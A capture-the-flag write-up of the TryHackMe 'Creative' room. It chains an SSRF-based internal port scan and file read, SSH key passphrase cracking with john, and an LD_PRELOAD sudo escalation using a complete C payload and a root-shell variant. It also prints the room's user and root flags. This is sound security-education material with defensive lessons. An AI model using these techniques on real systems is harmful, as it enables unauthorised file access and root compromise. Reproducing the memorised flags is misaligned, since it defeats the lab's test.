---
title: "TryHackMe Creative: SSRF File-Read to LD_PRELOAD Root"
date: 2026-12-20T22:10:00+05:30
lastmod: 2026-12-20T22:10:00+05:30
author: Animesh Roy
avatar: /img/avatar.jpeg
authorlink: https://anir0y.in
featureimage: img/thm-creative/00-thumbnail.png

categories:
  - TryHackMe
tags:
  - tryhackme
  - thm
  - rooms
  - SSRF
  - LD_PRELOAD
  - privilege escalation
  - boot2root
  - SSH key cracking
  - web exploitation

draft: false
description: "TryHackMe Creative walkthrough: abuse a beta vhost SSRF to read any file, loot an encrypted SSH key, crack it, then escalate to root with an LD_PRELOAD sudo rule."
---

| <script src="https://tryhackme.com/badge/434937"></script>| <a class="twitter-follow-button" href="https://twitter.com/anir0y" data-size="large"> Follow @anir0y<a>|
|---|---|
|Creative |![Creative room icon](https://cdn-images.tryhackme.com/room-icons/bab044b44df50036b61681f0778fced2.svg)|

Creative is an easy TryHackMe boot2root challenge that rewards patience over noise. The whole box turns on one finding: a forgotten beta subdomain whose "URL tester" is a blind SSRF, and behind it an internal service that happily serves the entire filesystem. From there it is a clean chain of reading files you should not be able to read, cracking what you loot, and abusing a single sudo rule. If you have enjoyed the SSRF pivot in my [Cloud Security Fundamentals writeup](/post/thm-room-cloudsecurityfundamentals/) or the env-based escalation in [Anonymous](/post/thm-room-anonymous/), this one sits right between them.

The room has one task with two flags: `user.txt` and `root.txt`. Here is the path end to end.

## Task 1: Recon and the beta subdomain

A service scan shows only two doors open.

```bash
  # nmap -sC -sV -T4 10.X.X.X
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.11
80/tcp open  http    nginx 1.18.0 (Ubuntu)
|_http-title: Did not follow redirect to http://creative.thm
```

Port 80 redirects to `creative.thm`, so that name goes into `/etc/hosts`. The main site is a static Bootstrap template with nothing to click. The interesting surface is a virtual host, so I fuzzed the `Host` header.

```bash
  # ffuf -u http://10.X.X.X/ -H "Host: FUZZ.creative.thm" -w subdomains.txt -fs 178
beta    [Status: 200, Size: 591]
```

`beta.creative.thm` is a "Beta URL Tester" that takes a URL in a POST form and reports whether it is alive. Any server that fetches a URL you control is worth a hard look for Server-Side Request Forgery.

## The SSRF behind the URL tester

The form posts a `url` parameter. Feeding it the loopback interface tells you a lot:

```bash
  # http://127.0.0.1:80 returns the full Creative Studio homepage
curl -s -H "Host: beta.creative.thm" -d "url=http://127.0.0.1:80/" http://10.X.X.X/
  # ...<title>Creative Studio | Free Bootstrap 4.3.x template</title>...

  # a closed or non-HTTP port just reports Dead
curl -s -H "Host: beta.creative.thm" -d "url=http://127.0.0.1:22/" http://10.X.X.X/
  # <p> Dead </p>
```

So the service reflects the fetched body for HTTP ports and prints `Dead` for everything else. That reflection turns the SSRF into an internal port scanner. Sweeping the usual high ports surfaces one internal-only listener.

```bash
  # for each port: POST url=http://127.0.0.1:PORT and keep the ones that are not "Dead"
PORT 1337 ALIVE
```

Port 1337 is a Python `http.server` **serving the machine's root directory**. The SSRF reflects its output, so I now have a read primitive for any path on the box.

```bash
curl -s -H "Host: beta.creative.thm" \
  -d "url=http://127.0.0.1:1337/" http://10.X.X.X/
  # Directory listing for /
  #   bin/ boot/ dev/ etc/ home/ ... root/ ... usr/ var/
```

{{< ad >}}

## Reading the filesystem through the SSRF

With a directory-listing file server exposed internally, I pivoted straight to the user's home. `--data-urlencode` keeps the path clean through curl.

```bash
rd(){ curl -s -H "Host: beta.creative.thm" \
  --data-urlencode "url=http://127.0.0.1:1337$1" http://10.X.X.X/; }

rd /home/saad/            # lists .bash_history, .ssh/, user.txt, start_server.py ...
rd /home/saad/user.txt    # 9a1ce90a7653d74ab98630b47b8b4a84
```

That is the user flag already: **`9a1ce90a7653d74ab98630b47b8b4a84`**. Two more files matter. The shell history leaks a password string, and the `.ssh` directory holds a private key.

![SSRF file-read on beta.creative.thm leaking user.txt, a password from .bash_history, and the encrypted id_rsa key](/img/thm-creative/01-ssrf-fileread.png)

```bash
rd /home/saad/.bash_history
  # ... echo "saad:MyStrongestPasswordYet$4291" > creds.txt ...

rd /home/saad/.ssh/id_rsa
  # -----BEGIN OPENSSH PRIVATE KEY-----
  # b3BlbnNzaC1rZXktdjEAAAAACmFlczI1Ni1jdHIAAAAGYmNyeXB0...
```

A quick honesty note on that history line: it is written inside double quotes, so when the author actually ran it, bash expanded `$4` (an empty positional parameter) and the file ended up holding `...Yet291`. The literal string `MyStrongestPasswordYet$4291`, with the dollar sign kept, is the value that matters later for `sudo`. Keep both forms in mind; the box accepts the literal one.

The key header shows `aes256-ctr` with `bcrypt`, so it is passphrase-protected. The leaked password is not that passphrase (I checked with `ssh-keygen -y -P`), so the key needs cracking.

## Cracking the SSH key passphrase

Standard `ssh2john` plus `john` against `rockyou` settles it in seconds.

```bash
ssh2john id_rsa > saad.hash
john --wordlist=/usr/share/wordlists/rockyou.txt saad.hash
  # sweetness   (/root/saad_id_rsa)
```

The passphrase is **`sweetness`**. SSH on this box only accepts public-key auth, so the key plus passphrase is the way in as `saad`, and the user flag is confirmed on disk.

![Cracking the id_rsa passphrase with john, logging in as saad, and reading root.txt after the LD_PRELOAD escalation](/img/thm-creative/02-crack-privesc.png)

## Root via an LD_PRELOAD sudo rule

As `saad`, `sudo -l` is the first stop. Its password is the leaked literal `MyStrongestPasswordYet$4291`.

```bash
sudo -l
  # Matching Defaults entries for saad:
  #     env_reset, mail_badpass, secure_path=..., env_keep+=LD_PRELOAD
  # User saad may run the following commands:
  #     (root) /usr/bin/ping
```

Two things line up for a textbook escalation. First, `saad` can run `/usr/bin/ping` as root. Second, and this is the real gift, `env_keep+=LD_PRELOAD` tells sudo to preserve the `LD_PRELOAD` environment variable into the privileged command. That means any shared object I name in `LD_PRELOAD` gets loaded into `ping` while it runs as root, and its constructor runs with root privileges.

The payload is a tiny shared library whose constructor reads the root flag with plain syscalls and drops a world-readable copy. I deliberately avoided `system()` here: the box was tight on process slots during testing, and a `fork` from the constructor would have failed, so the direct `open`/`read`/`write` version is both simpler and more robust.

```c
#include <fcntl.h>
#include <unistd.h>
void _init() {
    setgid(0); setuid(0);
    int in = open("/root/root.txt", O_RDONLY);
    char buf[512];
    int n = read(in, buf, sizeof(buf));
    int out = open("/tmp/r2.txt", O_WRONLY | O_CREAT | O_TRUNC, 0666);
    write(out, buf, n);
}
```

```bash
gcc -fPIC -shared -nostartfiles -o /tmp/s2.so /tmp/s2.c
sudo LD_PRELOAD=/tmp/s2.so /usr/bin/ping -c1 127.0.0.1
cat /tmp/r2.txt
  # 992bfd94b90da48634aed182aae7b99f
```

For a full interactive shell, swap the constructor body for `system("/bin/bash -p")` and you land in a root prompt instead. Either way the root flag is **`992bfd94b90da48634aed182aae7b99f`**.

![TryHackMe Creative room marked 100 percent complete](/img/thm-creative/03-room-complete.jpg)

## Two takeaways

First, an SSRF is only as dangerous as what it can reach, and here it could reach a file server bound to localhost that nobody expected the outside world to touch. The lesson that carries to real targets: when a fetcher responds differently to open versus closed ports, map the internal surface before assuming the SSRF is low impact. A boring "is this URL alive" feature became arbitrary file read because an internal service trusted the loopback interface.

Second, `env_keep+=LD_PRELOAD` in a sudoers policy is a quiet full compromise. The allowed binary almost does not matter; preserving `LD_PRELOAD` into any root command hands an attacker code execution as root through the dynamic linker. If you audit sudoers, treat every `env_keep` entry that carries a loader variable (`LD_PRELOAD`, `LD_LIBRARY_PATH`) as equivalent to `NOPASSWD: ALL`.

One operational footnote from this run: hammering the target over SSH exhausted the low-privilege user's process limit and wedged the box, so I redeployed a fresh machine before the final clean escalation. Static flags make that cost-free, but it is a reminder to pace connection attempts against a lab VM.

Room solved 100%: 1 task, 2 answers.
